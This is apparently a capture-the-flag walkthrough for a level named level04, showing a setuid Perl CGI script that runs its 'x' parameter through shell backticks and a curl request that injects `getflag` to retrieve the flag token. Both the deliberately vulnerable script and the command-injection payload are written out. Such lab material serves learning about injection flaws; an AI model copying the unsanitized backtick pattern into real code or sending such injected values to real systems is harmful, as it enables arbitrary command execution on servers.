$ ls -la
-rwsr-sr-x  1 flag04  level04  152 Mar  5  2016 level04.pl

$ cat level04.pl
#!/usr/bin/perl
# localhost:4747
use CGI qw{param};
print "Content-type: text/html\n\n";
sub x {
  $y = $_[0];
  print `echo $y 2>&1`;
}
x(param("x"));

-> Send a request to the script with curl and supply it the parameter x=getflag

$ curl 'localhost:4747/level04.pl?x=`getflag`'
Check flag.Here is your token : ne2searoevaevoem4ov4ar8ap
